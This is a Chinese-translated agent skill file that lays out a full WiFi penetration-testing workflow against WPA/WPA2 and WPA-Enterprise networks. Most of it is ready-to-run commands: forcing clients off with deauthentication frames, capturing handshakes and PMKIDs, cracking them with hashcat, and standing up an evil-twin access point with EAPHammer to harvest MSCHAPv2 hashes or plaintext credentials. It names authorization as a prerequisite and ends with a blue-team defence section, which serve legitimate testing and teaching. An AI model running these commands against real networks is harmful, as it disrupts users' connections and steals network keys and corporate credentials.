---
name: wifi-penetration-testing
title: WiFi 渗透测试
description: 针对无线网络（802.11）开展全面的渗透测试。在评估组织的物理/无线边界时使用本技能。涵盖监听模式、数据包注入、通过四次握手与 PMKID 破解 WPA/WPA2 PSK、WPA Enterprise（802.1x）邪恶双胞胎攻击、WPS PIN 暴力破解，以及流氓接入点部署。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [wifi, wireless-pentest, wpa2, aircrack-ng, evil-twin, hashcat, pmkid, 802.1x]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/wireless-iot/wifi-penetration-testing/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# WiFi 渗透测试

## 使用场景
- 在红队物理评估或无线渗透测试期间。
- 在评估企业 WPA2/WPA3-PSK 或 WPA-Enterprise（802.1x）网络的安全性时。
- 在测试流氓接入点，或评估无线入侵防御系统（WIPS）时。
- 在尝试从目标设施的停车场/大堂发起初始访问时。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当工具
- 理解目标技术栈与架构
- 已准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：硬件准备与侦察

```bash
# 1. 确保你有一块支持监听模式与数据包注入的无线网卡
# （例如 Alfa AWUS036ACH、Panda PAU09）

# 2. 结束干扰的网络管理进程
sudo airmon-ng check kill

# 3. 将接口切换为监听模式（假设接口为 wlan0）
sudo airmon-ng start wlan0
# 接口变为 wlan0mon

# 4. 发现网络（BSSID、信道、加密方式、客户端）
sudo airodump-ng wlan0mon
# 记录目标的 BSSID、信道（-c）以及已连接客户端的 MAC 地址。
```

### 阶段 2：WPA/WPA2 PSK — 四次握手捕获

```bash
# 概念：对已连接客户端进行去认证，迫使其重新连接。
# 当它们重新连接时，捕获四次加密握手。

# 1. 将 airodump-ng 聚焦到特定 AP 与信道，并保存输出
sudo airodump-ng -c TARGET_CHANNEL --bssid TARGET_BSSID -w capture_file wlan0mon

# 2. 在新终端中，向特定客户端发送去认证帧
sudo aireplay-ng -0 5 -a TARGET_BSSID -c CLIENT_MAC wlan0mon

# 3. 观察 airodump-ng 窗口中的 "WPA handshake: TARGET_BSSID"
# 捕获后，将 .cap 文件转换为 Hashcat 可破解的格式
hcxpcapngtool -o hash.hc22000 -E essidlist capture_file*.cap
```

### 阶段 3：WPA/WPA2 PSK — 无客户端 PMKID 攻击

```bash
# 概念：直接从 AP 提取 PMKID，无需任何已连接客户端。
# 比等待四次握手安静得多，也更可靠。

# 1. 使用 hcxdumptool 攻击 AP 并请求 PMKID
sudo hcxdumptool -i wlan0mon -o pmkid_capture.pcapng --enable_status=1 --filterlist_ap=target_bssid.txt --filtermode=2

# 2. 等待 PMKID 被捕获（可能需要几分钟）

# 3. 将 pcapng 转换为 hashcat 格式
hcxpcapngtool -o hash.hc22000 pmkid_capture.pcapng
```

### 阶段 4：离线破解（Hashcat）

```bash
# 将捕获的 hash.hc22000 带回性能强劲的 GPU 破解设备

# 1. 使用 RockYou 进行字典攻击
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt

# 2. 基于规则的攻击（例如 OneRuleToRuleThemAll）
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt -r /path/to/rules/OneRuleToRuleThemAll.rule

# 3. 掩码攻击（例如已知的公司密码模式：CompanyNAME2024!）
hashcat -m 22000 -a 3 hash.hc22000 "CompanyNAME?d?d?d?d!"
```

### 阶段 5：WPA Enterprise（802.1x）邪恶双胞胎攻击

```bash
# 概念：搭建一个与企业网络同名 SSID 的伪造 AP。
# 诱骗笔记本/手机连接，并窃取其 MSCHAPv2 哈希。

# 1. 使用 EAPHammer 搭建带自签名证书的流氓 AP
sudo ./eaphammer --bssid 11:22:33:44:55:66 --essid "Corp-WiFi" --channel 6 --interface wlan0mon --creds

# 2. 当客户端尝试连接时，EAPHammer 执行降级攻击，
# 并捕获 NT 哈希或明文凭据（取决于客户端配置）。

# 3. 使用 asleap 或 hashcat 破解捕获的 MSCHAPv2 哈希
hashcat -m 5500 hashes.txt /usr/share/wordlists/rockyou.txt
```

### 阶段 6：自动化测试工具

```bash
# 对于快速评估，可使用 Wifite 自动化侦察、
# 去认证、PMKID 获取与基础破解流程。

sudo wifite --kill --dict /usr/share/wordlists/rockyou.txt
```

## 🔵 蓝队检测与防御
- **强口令短语**：使用 WPA2/WPA3，密码大于 16 个随机字符，以有效抵消离线破解。
- **部署 WPA3**：严格迁移到 WPA3；它通过对等实体同时认证（Simultaneous Authentication of Equals，SAE）抵御离线字典攻击，防止 PMKID 与握手捕获。
- **证书校验**：对于 WPA-Enterprise（802.1x），通过组策略（Windows）或 MDM 配置文件强制严格的服务器证书校验，以阻止邪恶双胞胎/EAP 降级攻击。
- **部署 WIPS/WIDS**：部署健壮的无线入侵防御系统，以检测 PMKID 请求、大规模去认证帧，以及广播企业 SSID 的流氓 AP。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 监听模式 | 网络接口模式，拦截空中的所有无线流量，而不仅是发往本机的流量 |
| 四次握手 | WPA/WPA2 中 AP 与客户端之间认证并建立密钥的过程 |
| PMKID | Pairwise Master Key Identifier，可被提取，从而在无客户端的情况下离线破解密码 |
| 邪恶双胞胎 | 冒充合法 AP 的流氓接入点，用于截获凭据或流量 |
| EAP/802.1x | 可扩展认证协议，用于 WPA-Enterprise，用户拥有独立凭据（用户名/密码/证书） |

## 输出格式
```
WiFi 渗透测试报告
===============================
SSID 目标：CorpNet-Guest
BSSID：00:1A:2B:3C:4D:5E
加密：WPA2-PSK (CCMP)

执行的攻击向量：无客户端 PMKID 提取
离线破解方法：字典（RockYou）+ Best64 规则集
GPU 设备耗时：12 分钟

得到的预共享密钥（PSK）：Summer2023!

影响：完全访问访客网络段。
建议：立即将 PSK 更新为至少 16 个字符的高熵字符串。将访客网络与内部路由完全隔离。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Hashcat：[WPA/WPA2 Cracking Guide](https://hashcat.net/wiki/doku.php?id=cracking_wpawpa2)
- EAPHammer：[GitHub](https://github.com/s0lst1c3/eaphammer)
- Aircrack-ng：[Documentation](https://www.aircrack-ng.org/doku.php)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/wireless-iot/wifi-penetration-testing/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
